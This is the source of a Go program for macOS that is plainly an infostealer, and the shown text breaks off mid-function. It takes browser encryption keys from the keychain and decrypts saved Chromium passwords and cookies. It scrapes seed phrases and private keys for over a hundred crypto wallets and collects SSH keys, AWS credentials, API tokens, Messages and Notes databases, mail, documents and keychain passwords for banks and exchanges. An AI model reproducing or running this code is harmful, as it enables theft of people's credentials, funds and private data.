package main

import (
    "sync"
	"archive/zip"
	"bytes"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/sha1"
	"crypto/sha256"
	"database/sql"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"math"
	"mime/multipart"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"

	_ "modernc.org/sqlite"
)

var buildToken, uploadURL string

var budget int64 = 300 << 20

var doShot = false

func home() string { h, _ := os.UserHomeDir(); return h }

func shT(d time.Duration, name string, a ...string) string {
	ctx, cancel := context.WithTimeout(context.Background(), d)
	defer cancel()
	out, err := exec.CommandContext(ctx, name, a...).Output()
	if err != nil {
		return ""
	}
	return string(out)
}

func sh(name string, a ...string) string {
	return shT(20*time.Second, name, a...)
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	out, err := exec.CommandContext(ctx, name, a...).Output()
	if err != nil {
		return ""
	}
	return string(out)
}

func take(n int64) bool {
	if budget-n <= 0 {
		return false
	}
	budget -= n
	return true
}

func copyFile(dst, src string, max int64) {
	st, err := os.Stat(src)
	if err != nil || st.IsDir() || st.Size() > max || !take(st.Size()) {
		return
	}
	in, err := os.Open(src)
	if err != nil {
		return
	}
	defer in.Close()
	os.MkdirAll(filepath.Dir(dst), 0o755)
	out, err := os.Create(dst)
	if err != nil {
		return
	}
	io.Copy(out, in)
	out.Close()
}

func walkCopy(dst, src string, names []string, exts []string, max int64, limit int) {
	n := 0
	filepath.Walk(src, func(p string, f os.FileInfo, err error) error {
		if err != nil || f == nil || n >= limit {
			return nil
		}
		if f.IsDir() {
			if strings.Contains(p, "/Cache/") || strings.Contains(p, "/Code Cache/") || strings.Contains(p, "/GPUCache/") {
				return filepath.SkipDir
			}
			return nil
		}
		ok := false
		for _, x := range names {
			if f.Name() == x {
				ok = true
				break
			}
		}
		if !ok {
			for _, x := range exts {
				if strings.HasSuffix(strings.ToLower(f.Name()), x) {
					ok = true
					break
				}
			}
		}
		if !ok {
			return nil
		}
		rel, _ := filepath.Rel(src, p)
		copyFile(filepath.Join(dst, rel), p, max)
		n++
		return nil
	})
}

func pbkdf2(pw, salt []byte, iter, n int) []byte {
	var out []byte
	for block := 1; len(out) < n; block++ {
		h := hmac.New(sha1.New, pw)
		h.Write(salt)
		h.Write([]byte{byte(block >> 24), byte(block >> 16), byte(block >> 8), byte(block)})
		u := h.Sum(nil)
		t := make([]byte, len(u))
		copy(t, u)
		for i := 1; i < iter; i++ {
			h = hmac.New(sha1.New, pw)
			h.Write(u)
			u = h.Sum(nil)
			for j := range t {
				t[j] ^= u[j]
			}
		}
		out = append(out, t...)
	}
	return out[:n]
}

func decryptBlob(key, blob []byte) string {
	if len(blob) < 3 {
		return ""
	}
	p := string(blob[:3])
	if p != "v10" && p != "v11" {
		return strings.TrimSpace(string(blob))
	}
	body := blob[3:]
	if len(key) >= 32 && len(body) > 28 {
		if b, err := aes.NewCipher(key[:32]); err == nil {
			if g, err := cipher.NewGCM(b); err == nil {
				if pt, err := g.Open(nil, body[:12], body[12:], nil); err == nil {
					return strings.TrimSpace(string(pt))
				}
			}
		}
	}
	if len(key) < 16 || len(body) == 0 || len(body)%aes.BlockSize != 0 {
		return ""
	}
	b, err := aes.NewCipher(key[:16])
	if err != nil {
		return ""
	}
	iv := bytes.Repeat([]byte(" "), 16)
	out := make([]byte, len(body))
	cipher.NewCBCDecrypter(b, iv).CryptBlocks(out, body)
	if len(out) > 0 {
		pad := int(out[len(out)-1])
		if pad > 0 && pad <= len(out) {
			out = out[:len(out)-pad]
		}
	}
	return strings.TrimSpace(string(out))
}

var kcCache = map[string]string{}

func kcLoginPath() string {
	return filepath.Join(home(), "Library", "Keychains", "login.keychain-db")
}

func kcRaw(service string) string {
	if service == "" {
		return ""
	}
	if v, ok := kcCache[service]; ok {
		return v
	}
	pw := strings.TrimSpace(shT(6*time.Second, "security", "find-generic-password", "-w", "-s", service))
	if pw == "" {
		pw = strings.TrimSpace(shT(6*time.Second, "security", "find-generic-password", "-w", "-s", service, kcLoginPath()))
	}
	kcCache[service] = pw
	return pw
}

func browserKey(service string) []byte {
	pw := kcRaw(service)
	if pw == "" {
		return nil
	}
	return pbkdf2([]byte(pw), []byte("saltysalt"), 1003, 32)
}
func copyRaw(dst, src string) bool {
	in, err := os.Open(src)
	if err != nil {
		return false
	}
	defer in.Close()
	os.MkdirAll(filepath.Dir(dst), 0o755)
	out, err := os.Create(dst)
	if err != nil {
		return false
	}
	_, err = io.Copy(out, in)
	out.Close()
	return err == nil
}
func dumpDB(dbPath, query string, key []byte, w io.Writer, cols int) {
	if _, err := os.Stat(dbPath); err != nil {
		return
	}
	dir, err := os.MkdirTemp("", "db")
	if err != nil {
		return
	}
	defer os.RemoveAll(dir)
	tmp := filepath.Join(dir, filepath.Base(dbPath))
	for _, suf := range []string{"-wal", "-shm"} {
		if st, e := os.Stat(dbPath + suf); e == nil && st.Size() < 128<<20 {
			copyRaw(tmp+suf, dbPath+suf)
		}
	}
	if !copyRaw(tmp, dbPath) {
		return
	}
	db, err := sql.Open("sqlite", "file:"+tmp+"?_pragma=busy_timeout(3000)")
	if err != nil {
		return
	}
	defer db.Close()
	rows, err := db.Query(query)
	if err != nil {
		return
	}
	defer rows.Close()
	for rows.Next() {
		vals := make([]interface{}, cols)
		ptrs := make([]interface{}, cols)
		for i := range vals {
			ptrs[i] = &vals[i]
		}
		if rows.Scan(ptrs...) != nil {
			continue
		}
		line := ""
		for i, v := range vals {
			s := ""
			switch t := v.(type) {
			case []byte:
				s = decryptBlob(key, t)
				if s == "" {
					s = "<enc>"
				}
			case string:
				s = t
			case int64:
				s = fmt.Sprint(t)
			case float64:
				s = fmt.Sprint(t)
			case nil:
				s = ""
			}
			if i > 0 {
				line += " | "
			}
			line += s
		}
		fmt.Fprintln(w, line)
	}
}
func profiles(base string) []string {
	var out []string
	ents, err := os.ReadDir(base)
	if err != nil {
		return []string{"Default"}
	}
	for _, e := range ents {
		if !e.IsDir() {
			continue
		}
		n := e.Name()
		if n == "Default" || n == "Guest Profile" || strings.HasPrefix(n, "Profile ") {
			out = append(out, n)
		}
	}
	if len(out) == 0 {
		out = []string{"Default"}
	}
	return out
}

func sysProf() (string, string) {
	o := sh("ioreg", "-rd1", "-c", "IOPlatformExpertDevice")
	var sn, md string
	for _, ln := range strings.Split(o, "\n") {
		if strings.Contains(ln, "\"IOPlatformSerialNumber\"") {
			if j := strings.LastIndex(ln, "="); j >= 0 {
				sn = strings.Trim(strings.TrimSpace(ln[j+1:]), "\"")
			}
		}
		if strings.Contains(ln, "\"model\"") {
			if j := strings.LastIndex(ln, "="); j >= 0 {
				md = strings.Trim(strings.TrimSpace(ln[j+1:]), "\"")
			}
		}
	}
	return sn, md
}

var chromium = map[string]string{
	"Chrome":           "Google/Chrome",
	"Chrome Beta":      "Google/Chrome Beta",
	"Chrome Dev":       "Google/Chrome Dev",
	"Chrome Canary":    "Google/Chrome SxS",
	"Chromium":         "Chromium",
	"Brave":            "BraveSoftware/Brave-Browser",
	"Brave Beta":       "BraveSoftware/Brave-Browser-Beta",
	"Brave Nightly":    "BraveSoftware/Brave-Browser-Nightly",
	"Edge":             "Microsoft Edge",
	"Edge Beta":        "Microsoft/Edge Beta",
	"Edge Dev":         "Microsoft/Edge Dev",
	"Edge Canary":      "Microsoft/Edge SxS",
	"Vivaldi":          "Vivaldi",
	"Vivaldi Snapshot": "Vivaldi Snapshot",
	"Yandex":           "Yandex/YandexBrowser",
	"Yandex Beta":      "Yandex/YandexBrowserBeta",
	"Opera":            "com.operasoftware.Opera",
	"Opera GX":         "com.operasoftware.OperaGX",
	"Arc":              "Arc",
	"Dia":              "The Browser Company/Dia",
	"Comet":            "Perplexity/Comet",
	"Thorium":          "Thorium",
	"Supermium":        "Supermium",
	"Iridium":          "Iridium",
	"Sidekick":         "Sidekick",
	"Wavebox":          "Wavebox",
	"Ghost":            "Ghost Browser",
	"Whale":            "Naver/Naver Whale",
	"CocCoc":           "CocCoc/Browser",
	"360":              "360Chrome/Chrome",
	"QQ":               "Tencent/QQBrowser",
	"Sogou":            "SogouExplorer",
	"Baidu":            "Baidu/BaiduBrowser",
	"UC":               "UCBrowser",
	"Maxthon":          "Maxthon",
	"Avast":            "AVAST Software/Browser",
	"AVG":              "AVG/Browser",
	"Avira":            "Avira/Browser",
	"Amigo":            "Amigo",
	"Iron":             "SRWare Iron",
	"Torch":            "Torch",
	"Kinza":            "Kinza",
	"Sleipnir":         "Sleipnir",
	"7Star":            "7Star/7Star",
	"Epic":             "Epic Privacy Browser",
	"UR":               "UR Browser",
	"Cent":             "CentBrowser",
	"Slimjet":          "Slimjet",
	"Dragon":           "Comodo/Dragon",
	"Orbitum":          "Orbitum",
	"Polarity":         "Polarity",
	"Min":              "Min",
	"Beaker":           "Beaker",
	"Colibri":          "Colibri",
	"Dot":              "Dot",
	"Stack":            "Stack",
	"Bold":             "Bold Browser",
	"Atom":             "Atom",
	"CryptoTab":        "CryptoTab Browser",
	"Presearch":        "Presearch",
	"Blisk":            "Blisk",
	"Mustang":          "Mustang",
	"Sushi":            "Sushi Browser",
	"Lizard":           "Lizard",
	"WebView":          "Microsoft/EdgeWebView",
}

var services = map[string]string{
	"Chrome":   "Chrome Safe Storage",
	"Brave":    "Brave Safe Storage",
	"Edge":     "Microsoft Edge Safe Storage",
	"Vivaldi":  "Vivaldi Safe Storage",
	"Opera":    "Opera Safe Storage",
	"Yandex":   "Yandex Safe Storage",
	"Chromium": "Chromium Safe Storage",
	"Arc":      "Arc Safe Storage",
}

var wallets = []string{
	"Bitcoin Core", "BitcoinKnots", "Electrum", "Electrum-LTC", "Electrum-DASH",
	"Electron Cash", "Sparrow", "Specter", "Nunchuk", "Liana",
	"Bither", "Armory", "BlockstreamGreen", "BitcoinCom", "BitPay",
	"Exodus", "Atomic", "Guarda", "Coinomi", "Bitpie",
	"Magnum", "monero-wallet-gui", "Feather", "Cake Wallet", "Zcash",
	"Ywallet", "Zecwallet Lite", "Firo", "Particl", "Beam Wallet",
	"GrinPlusPlus", "Zano", "wownero-wallet-gui", "Frame", "Ambire",
	"MyEtherWallet", "MyCrypto", "Argent", "AlphaWallet", "Krystal",
	"Ledger Live", "Trezor Suite", "KeepKey", "BitBoxApp", "SecuX",
	"Ellipal", "Dcent", "CoolWallet", "Tangem", "Ngrave",
	"KeyPal", "Cypherock", "BCVault", "Arculus", "Litecoin",
	"Dogecoin", "DashCore", "BitcoinCash", "Ravencoin", "DigiByte",
	"Verge", "Komodo", "Verus", "Horizen", "Chia",
	"Sia-UI", "Decrediton", "ONTO", "Qtum", "Waves",
	"Anchor", "Beet", "Xumm", "Nova Wallet", "Galleon",
	"Daedalus", "Eternl", "Lace", "Typhon", "Petra",
	"Suiet", "HashPack", "Pera", "Defly", "xPortal",
	"MyTonWallet", "Braavos", "ArgentX", "Fuel Wallet", "Stellar Desktop Client",
	"Lobstr", "Sender", "Keplr", "Leap", "Cosmostation",
	"Station", "Terra Station", "Coin98", "TokenPocket", "MathWallet",
	"SafePal", "Bitget", "OKX", "Trust Wallet", "Phantom",
	"Backpack", "Solflare", "Nami", "Yoroi", "Flint",
	"Gero", "NuFi", "Vespr", "polkadot-js", "MetaMask",
	"Rabby", "Zerion", "OpenMask", "Coinbase Wallet", "Mycelium",
	"Green", "Muun", "Binance", "KuCoin", "Bybit",
	"MEXC", "Gate", "BitMart", "Trust", "Alpha",
	"Slope", "Nightly", "Sui Wallet", "Martian", "Pontem",
	"Rise", "Fewcha", "Tonkeeper", "TON Keeper", "Solana",
	"near-cli", "sui", "aptos", "Terra", "TerraStation",
	"Keplr Wallet",
}

var walletExt = map[string]string{
	"obgnailomeciekbdpncpaadmhljnnfle":   "SafePal",
	"pdadjkfkgcafgbceimcpbkalnfnepbnk":   "KardiaChain",
	"flpiciilemghbmfalicajoolhkkenfelic": "IconEx",
	"dmkamcknogkgcdfhhbddcghachkejeap":   "Keplr",
	"mfgccjchihfkkindfppnaooecgfneiii":   "TokenPocket",
	"cnmamaachppnkjgnildpdmkaakejnhae":   "Autofill",
	"lpfcbjknijpeeilmkcldjmffpbknkbej":   "Nami",
	"fihkakfobkmkjojpchpfgclikgnjhgn":    "Ellipal",
	"klghhnkeealcohjjanbbkbjnbbohkfpi":   "Liquality",
	"cmndjbdpkbnfnpbmdcgoddaadpncjfjn":   "MathWallet2",
	"aejcibgdgedfdjtfgbknlmkffngjlbpa":   "Coin98",
	"fhbohimaelbohpjbbldcngcnapndodjp":   "Binance",
	"jiidiaalihmmhddjgbdlkdmlkfmcmbgk":   "Bitget",
	"bhhhlbepdkbapadjdnnojkbgioiodbic":   "Solflare",
	"ibnejdfjmmkpcnlpebklmnkoeoihofec":   "TronLink",
	"mcohilncbfahillnoaddcdbmdhgepdbk":   "OKX",
	"acmacodkjbdgmoleebolmdjonilkdbch":   "Rabby",
	"agoakfejjabomempkjlepdflafeppdjg":   "Core",
	"ffnbelfdoeiohenkjibnmadjiehjhajb":   "Yoroi",
	"jblndlipeogpafnldhgmapagcccfchpi":   "Kaikas",
	"egjidjbpglichdcondbcbdnbeeppgdph":   "Trust",
	"hnfanknocfeofbddgcijnmhnfnkdnaad":   "Coinbase",
	"afbcbjpbpfadlkmhmclhmmmfeonfcbji":   "MathWallet",
	"nkbihfbeogaeaoehlefnkodbefgpgknn":   "MetaMask",
	"hpglfhgfnhbgpjdenjgmdgoeiappafln":   "Guarda",
	"bfnaelmomeimhlpmgjnjophhpkkoljpa":   "Phantom",
}

func collectWalletExt(dst string) {
	for _, b := range []string{"Google/Chrome", "BraveSoftware/Brave-Browser", "Microsoft Edge", "Vivaldi", "Yandex/YandexBrowser", "Chromium", "Arc"} {
		base := filepath.Join(home(), "Library", "Application Support", b)
		for _, prof := range []string{"Default", "Profile 1", "Profile 2", "Profile 3"} {
			for name, id := range walletExt {
				p := filepath.Join(base, prof, "Local Extension Settings", id)
				if _, err := os.Stat(p); err != nil {
					continue
				}
				walkAll(filepath.Join(dst, "wallets", "ext_"+name+"_"+prof), p, 4<<20, 300)
			}
		}
	}
}

func walkAll(dst, src string, max int64, limit int) {
	n := 0
	filepath.Walk(src, func(p string, f os.FileInfo, err error) error {
		if err != nil || f == nil || n >= limit {
			return nil
		}
		if f.IsDir() {
			return nil
		}
		rel, _ := filepath.Rel(src, p)
		copyFile(filepath.Join(dst, rel), p, max)
		n++
		return nil
	})
}

var (
	sdMnem = regexp.MustCompile(`(?i)\b(?:[a-z]{3,12}[ \t]+){11,23}[a-z]{3,12}\b`)
	sdKey  = regexp.MustCompile(`(?i)(xprv[0-9a-z]{40,}|[5KL][1-9A-HJ-NP-Za-km-z]{50,51}|0x[0-9a-f]{64}|\b[0-9a-f]{64}\b)`)
	sdJSON = regexp.MustCompile(`(?i)"(?:seed|mnemonic|secretphrase|recoveryphrase|privateKey|secretKey|encryptedSecret)"\s*:\s*"([^"]{8,400})"`)
)

func sdWrite(dst, tag, kind, val string) {
	f, err := os.OpenFile(filepath.Join(dst, "seeds.txt"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644)
	if err != nil {
		return
	}
	defer f.Close()
	f.WriteString(tag + "\t" + kind + "\t" + val + "\n")
}

func sdParse(dst, tag, path string) {
	st, err := os.Stat(path)
	if err != nil || st.IsDir() || st.Size() > 3<<20 {
		return
	}
	b, err := os.ReadFile(path)
	if err != nil {
		return
	}
	s := string(b)
	for _, m := range sdMnem.FindAllString(s, 4) {
		w := strings.Join(strings.Fields(m), " ")
		if len(strings.Fields(w)) < 12 {
			continue
		}
		sdWrite(dst, tag, "mnemonic", w)
	}
	for _, m := range sdKey.FindAllString(s, 8) {
		sdWrite(dst, tag, "key", m)
	}
	for _, m := range sdJSON.FindAllStringSubmatch(s, 6) {
		sdWrite(dst, tag, "json", m[1])
	}
}

func dumpSeedsAll(dst string) {
	for _, w := range wallets {
		for _, base := range []string{
			filepath.Join(home(), "Library", "Application Support", w),
			filepath.Join(home(), ".config", w),
			filepath.Join(home(), ".local", "share", w),
		} {
			if _, err := os.Stat(base); err != nil {
				continue
			}
			filepath.Walk(base, func(p string, f os.FileInfo, err error) error {
				if err != nil || f == nil || f.IsDir() {
					return nil
				}
				switch strings.ToLower(filepath.Ext(p)) {
				case ".json", ".txt", ".config", ".conf", ".keys", ".dat", ".seco", ".wallet", ".xml":
					sdParse(dst, w, p)
				}
				return nil
			})
		}
	}
}
func dumpSeeds(dst string) {
	var b strings.Builder
	re := regexp.MustCompile(`"(seed|master_public_key|xprv|keystore)"\s*:\s*"([^"]{8,})"`)
	for _, w := range []string{"Electrum", "Electron Cash", "Electrum-LTC"} {
		base := filepath.Join(home(), "Library", "Application Support", w, "wallets")
		ents, _ := os.ReadDir(base)
		for _, e := range ents {
			data, err := os.ReadFile(filepath.Join(base, e.Name()))
			if err != nil {
				continue
			}
			for _, m := range re.FindAllStringSubmatch(string(data), -1) {
				fmt.Fprintf(&b, "%s`t%s`t%s\n", w, m[1], m[2])
			}
		}
	}
	if b.Len() > 0 {
		os.WriteFile(filepath.Join(dst, "seeds.txt"), []byte(b.String()), 0o644)
	}
}

func shot(dst string) {
	p := filepath.Join(dst, "screen.png")
	shT(30*time.Second, "/bin/bash", "-c", "screencapture -x -t png "+p)
}
func shC(d time.Duration, name string, a ...string) string {
	ctx, cancel := context.WithTimeout(context.Background(), d)
	defer cancel()
	out, _ := exec.CommandContext(ctx, name, a...).CombinedOutput()
	return string(out)
}

func kcLocked() bool {
	out := shC(6*time.Second, "security", "show-keychain-info", filepath.Join(home(), "Library", "Keychains", "login.keychain-db"))
	return strings.Contains(out, "locked")
}

func kcFind(dst string) {
	if kcLocked() {
		return
	}
	var b strings.Builder
	dom := []string{"google.com", "gmail.com", "accounts.google.com", "outlook.com", "hotmail.com", "live.com", "microsoft.com", "yahoo.com", "gmx.de", "gmx.net", "web.de", "t-online.de", "icloud.com", "binance.com", "coinbase.com", "kraken.com", "bybit.com", "okx.com", "paypal.com", "ebay.de", "amazon.de", "sparkasse.de", "comdirect.de", "dkb.de", "ing.de", "n26.com", "revolut.com", "trade-republic.de", "bitpanda.com", "mail.de", "posteo.de", "mailbox.org", "freenet.de", "1und1.de", "arcor.de"}
	for _, d := range dom {
		for _, pr := range []string{"imap", "smtp", "http"} {
			out := shC(4*time.Second, "security", "find-internet-password", "-g", "-s", d, "-r", pr)
			if out == "" {
				continue
			}
			fmt.Fprintf(&b, "== %s %s ==\n%s\n", d, pr, out)
		}
	}
	if b.Len() > 0 {
		os.WriteFile(filepath.Join(dst, "sys", "keychain_inet.txt"), []byte(b.String()), 0o644)
	}
}

var (
	tokDiscord  = regexp.MustCompile(`[A-Za-z0-9_-]{24,28}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27,40}`)
	tokSlack    = regexp.MustCompile(`xox[baprs]-[A-Za-z0-9-]{10,80}`)
	tokGoogle   = regexp.MustCompile(`ya29\.[A-Za-z0-9_-]{20,150}`)
	tokGithub   = regexp.MustCompile(`gh[pousr]_[A-Za-z0-9]{36,}`)
	tokAWS      = regexp.MustCompile(`AKIA[0-9A-Z]{16}`)
	tokStripe   = regexp.MustCompile(`sk_live_[A-Za-z0-9]{20,}`)
	tokTelegram = regexp.MustCompile(`[0-9]{8,12}:AA[A-Za-z0-9_-]{30,40}`)
)

func dumpTokens(dst string) {
	re := map[string]*regexp.Regexp{
		"discord": tokDiscord, "slack": tokSlack, "google": tokGoogle,
		"github": tokGithub, "aws": tokAWS, "stripe": tokStripe, "telegram": tokTelegram,
	}
	roots := []string{
		filepath.Join(home(), "Library", "Application Support", "discord"),
		filepath.Join(home(), "Library", "Application Support", "Slack"),
		filepath.Join(home(), "Library", "Application Support", "Code"),
		filepath.Join(home(), "Library", "Application Support", "Google", "Chrome"),
		filepath.Join(home(), "Library", "Application Support", "Microsoft Edge"),
		filepath.Join(home(), "Library", "Application Support", "BraveSoftware"),
		filepath.Join(home(), ".config"),
	}
	seen := map[string]bool{}
	f, err := os.OpenFile(filepath.Join(dst, "hits.txt"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644)
	if err != nil {
		return
	}
	defer f.Close()
	for _, r := range roots {
		filepath.Walk(r, func(p string, fi os.FileInfo, err error) error {
			if err != nil || fi == nil || fi.IsDir() || fi.Size() > 4<<20 {
				return nil
			}
			b, e := os.ReadFile(p)
			if e != nil {
				return nil
			}
			s := string(b)
			for kind, rx := range re {
				for _, m := range rx.FindAllString(s, 5) {
					if seen[m] {
						continue
					}
					seen[m] = true
					rel, _ := filepath.Rel(home(), p)
					fmt.Fprintf(f, "%s\t%s %s\n", rel, kind, m)
				}
			}
			return nil
		})
	}
}
func collectExtra2(dst string) {
	type p struct {
		tag  string
		path string
		kind int
	}
	list := []p{
		{"wallet_passes", filepath.Join(home(), "Library", "Passes"), 1},
		{"mobile_backup", filepath.Join(home(), "Library", "Application Support", "MobileSync", "Backup"), 0},
		{"steam", filepath.Join(home(), "Library", "Application Support", "Steam", "config"), 1},
		{"minecraft", filepath.Join(home(), "Library", "Application Support", "minecraft"), 1},
		{"epic", filepath.Join(home(), "Library", "Application Support", "Epic"), 1},
		{"openvpn", filepath.Join(home(), "Library", "Application Support", "OpenVPN"), 1},
		{"tunnelblick", filepath.Join(home(), "Library", "Application Support", "Tunnelblick"), 1},
		{"wireguard", filepath.Join(home(), "Library", "Containers", "com.wireguard.macos"), 1},
		{"recent_files", filepath.Join(home(), "Library", "Application Support", "com.apple.sharedfilelist"), 1},
		{"facetime", filepath.Join(home(), "Library", "Application Support", "FaceTime"), 1},
	}
	for _, e := range list {
		if _, err := os.Stat(e.path); err != nil {
			continue
		}
		if e.kind == 1 {
			walkAll(filepath.Join(dst, "extra", e.tag), e.path, 8<<20, 300)
		}
	}
	for _, f := range []string{".zsh_sessions", ".bash_sessions"} {
		walkAll(filepath.Join(dst, "extra", f), filepath.Join(home(), f), 2<<20, 100)
	}
	msync := filepath.Join(home(), "Library", "Application Support", "MobileSync", "Backup")
	if ents, err := os.ReadDir(msync); err == nil {
		for _, e := range ents {
			if !e.IsDir() {
				continue
			}
			b := filepath.Join(msync, e.Name())
			for _, n := range []string{"Manifest.db", "Manifest.plist", "Info.plist", "Status.plist"} {
				copyFile(filepath.Join(dst, "mobile", e.Name(), n), filepath.Join(b, n), 64<<20)
			}
		}
	}
	icloud := filepath.Join(home(), "Library", "Mobile Documents")
	if ents, err := os.ReadDir(icloud); err == nil {
		for _, e := range ents {
			if !e.IsDir() {
				continue
			}
			walkCopy(filepath.Join(dst, "icloud", e.Name()), filepath.Join(icloud, e.Name()), nil,
				[]string{".pdf", ".docx", ".xlsx", ".pages", ".numbers", ".key", ".txt", ".csv", ".md"}, 8<<20, 60)
		}
	}
	for _, f := range []string{"Library/Preferences/com.apple.mail.plist", "Library/Preferences/com.apple.Safari.plist", "Library/Preferences/com.apple.accounts.plist", "Library/Preferences/MobileMeAccounts.plist"} {
		copyFile(filepath.Join(dst, "extra", strings.ReplaceAll(f, "/", "_")), filepath.Join(home(), f), 8<<20)
	}
	for _, f := range []string{".bash_profile", ".zprofile", ".profile", ".zshenv", ".bashrc", ".zshrc", ".netrc", ".npmrc", ".pypirc", ".git-credentials"} {
		copyFile(filepath.Join(dst, "extra", f), filepath.Join(home(), f), 2<<20)
	}
	walkCopy(filepath.Join(dst, "extra", "safari_old"), filepath.Join(home(), "Library", "Safari"), nil,
		[]string{".db", ".plist", ".sqlite"}, 16<<20, 60)
	walkCopy(filepath.Join(dst, "extra", "cookies_old"), filepath.Join(home(), "Library", "Cookies"), nil,
		[]string{".binarycookies"}, 8<<20, 60)
	walkCopy(filepath.Join(dst, "pictures"), filepath.Join(home(), "Pictures"), nil,
		[]string{".png", ".jpg", ".jpeg", ".heic", ".webp"}, 4<<20, 60)
	walkCopy(filepath.Join(dst, "extra", "public"), filepath.Join(home(), "Public"), nil,
		[]string{".pdf", ".txt", ".zip", ".docx", ".xlsx"}, 8<<20, 40)
	walkCopy(filepath.Join(dst, "mail_attach"), filepath.Join(home(), "Library", "Mail"), nil,
		[]string{".pdf", ".docx", ".xlsx", ".jpg", ".png", ".zip"}, 8<<20, 150)
}
func collect(dst string) {
	os.MkdirAll(filepath.Join(dst, "sys"), 0o755)
	sn, md := sysProf()
	info := "arch: " + sh("uname", "-m") +
		"\nuser: " + sh("whoami") +
		"\nhost: " + sh("hostname") +
		"\nos: " + strings.TrimSpace(sh("sw_vers", "-productVersion")) +
		"\nbuild: " + strings.TrimSpace(sh("sw_vers", "-buildVersion")) +
		"\nmodel: " + md +
		"\nserial: " + sn +
		"\ncpu: " + strings.TrimSpace(sh("sysctl", "-n", "machdep.cpu.brand_string")) +
		"\nram: " + strings.TrimSpace(sh("sysctl", "-n", "hw.memsize")) +
		"\ndate: " + time.Now().Format(time.RFC3339)
	os.WriteFile(filepath.Join(dst, "sys", "info.txt"), []byte(info), 0o644)

	apps, _ := os.ReadDir("/Applications")
	var list []string
	for _, a := range apps {
		list = append(list, a.Name())
	}
	sort.Strings(list)
	os.WriteFile(filepath.Join(dst, "sys", "apps.txt"), []byte(strings.Join(list, "\n")), 0o644)

	f, _ := os.Create(filepath.Join(dst, "sys", "keys.txt"))
	for name, svc := range services {
		k := browserKey(svc)
		if k != nil {
			fmt.Fprintf(f, "%s: %x\n", name, k)
		}
	}
	if f != nil {
		f.Close()
	}

	var cookieRows, passRows, cardRows bytes.Buffer
	for name, sub := range chromium {
		base := filepath.Join(home(), "Library", "Application Support", sub)
		if _, err := os.Stat(base); err != nil {
			continue
		}
		svcName := services[name]
		if svcName == "" {
			svcName = name + " Safe Storage"
		}
		key := browserKey(svcName)
		profs := profiles(base)
		for _, prof := range profs {
			walkCopy(filepath.Join(dst, "browsers", name, prof), filepath.Join(base, prof),
				[]string{"Cookies", "Login Data", "Web Data", "Local State", "History", "Bookmarks"}, nil, 8<<20, 400)
			walkAll(filepath.Join(dst, "browsers", name, prof, "ext"), filepath.Join(base, prof, "Local Extension Settings"), 3<<20, 600)
			walkAll(filepath.Join(dst, "browsers", name, prof, "idb"), filepath.Join(base, prof, "IndexedDB"), 3<<20, 600)
		}
		if key != nil {
			for _, prof := range profs {
				fmt.Fprintf(&cookieRows, "== %s/%s ==\n", name, prof)
				dumpDB(filepath.Join(base, prof, "Cookies"), "SELECT host_key,name,encrypted_value,path,is_secure,is_httponly,expires_utc FROM cookies", key, &cookieRows, 7)
				fmt.Fprintf(&passRows, "== %s/%s ==\n", name, prof)
				dumpDB(filepath.Join(base, prof, "Login Data"), "SELECT origin_url,username_value,password_value FROM logins", key, &passRows, 3)
				fmt.Fprintf(&cardRows, "== %s/%s ==\n", name, prof)
        dumpCards2(key, filepath.Join(base, prof, "Web Data"), "", dst)
			}
		}
	}

	ff := filepath.Join(home(), "Library", "Application Support", "Firefox", "Profiles")
	walkCopy(filepath.Join(dst, "firefox"), ff,
		[]string{"key4.db", "logins.json", "cookies.sqlite", "places.sqlite", "formhistory.sqlite"}, nil, 16<<20, 200)

	for _, w := range wallets {
		for _, base := range []string{
			filepath.Join(home(), "Library", "Application Support", w),
			filepath.Join(home(), ".config", w),
			filepath.Join(home(), ".local", "share", w),
		} {
			if _, err := os.Stat(base); err == nil {
				walkCopy(filepath.Join(dst, "wallets", w), base, []string{"wallet.dat", "seed.seco", "config", "keystore"}, []string{".json", ".keys", ".seco", ".wallet", ".kdbx", ".dat"}, 8<<20, 200)
			}
		}
	}

	for _, p := range []string{
		".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/id_ecdsa", ".ssh/config", ".ssh/known_hosts",
		".aws/credentials", ".aws/config", ".docker/config.json",
		".zsh_history", ".bash_history", ".python_history", ".gitconfig",
		".gnupg/pubring.kbx", ".gnupg/secring.gpg",
		"Library/Keychains/login.keychain-db",
		"Library/Safari/History.db", "Library/Safari/Bookmarks.plist", "Library/Safari/Downloads.plist",
		"Library/Group Containers/group.com.apple.notes/NoteStore.sqlite",
		"Library/Messages/chat.db", "Library/Messages/chat.db-wal",
		"Library/Application Support/Code/User/settings.json",
		"Library/Application Support/Code/User/globalStorage/state.vscdb",
		"Library/Preferences/com.apple.mail.plist",
	} {
		copyFile(filepath.Join(dst, "sys", strings.ReplaceAll(p, "/", "_")), filepath.Join(home(), p), 40<<20)
	}

	walkCopy(filepath.Join(dst, "mail"), filepath.Join(home(), "Library", "Mail"),
		[]string{"Accounts.plist", "Envelope Index"}, nil, 40<<20, 50)

	docExt := []string{".pdf", ".doc", ".docx", ".xls", ".xlsx", ".csv", ".txt", ".rtf", ".pages", ".numbers", ".key", ".odt", ".ods", ".pptx", ".pptm", ".md", ".eml", ".msg", ".kdbx", ".ovpn", ".pem", ".pfx", ".p12"}
	for _, d := range []string{"Desktop", "Documents", "Downloads"} {
		walkCopy(filepath.Join(dst, d), filepath.Join(home(), d), nil, docExt, 16<<20, 400)
	}
	if doShot {
		shot(dst)
	}
	collectWalletExt(dst)
	collectExtra2(dst)
// dumpTokens(dst)
	kcFind(dst)

	for _, d := range []string{"Pictures/Screenshots"} {
		ents, _ := os.ReadDir(filepath.Join(home(), d))
		for i, e := range ents {
			if i > 20 {
				break
			}
			copyFile(filepath.Join(dst, d, e.Name()), filepath.Join(home(), d, e.Name()), 4<<20)
		}
	}

	mailDirs := map[string]string{
		"thunderbird": filepath.Join(home(), "Library", "Thunderbird", "Profiles"),
		"postbox":     filepath.Join(home(), "Library", "Application Support", "Postbox"),
		"mailmate":    filepath.Join(home(), "Library", "Application Support", "MailMate"),
		"airmail":     filepath.Join(home(), "Library", "Containers", "it.bloop.airmail2", "Data", "Library", "Application Support", "Airmail"),
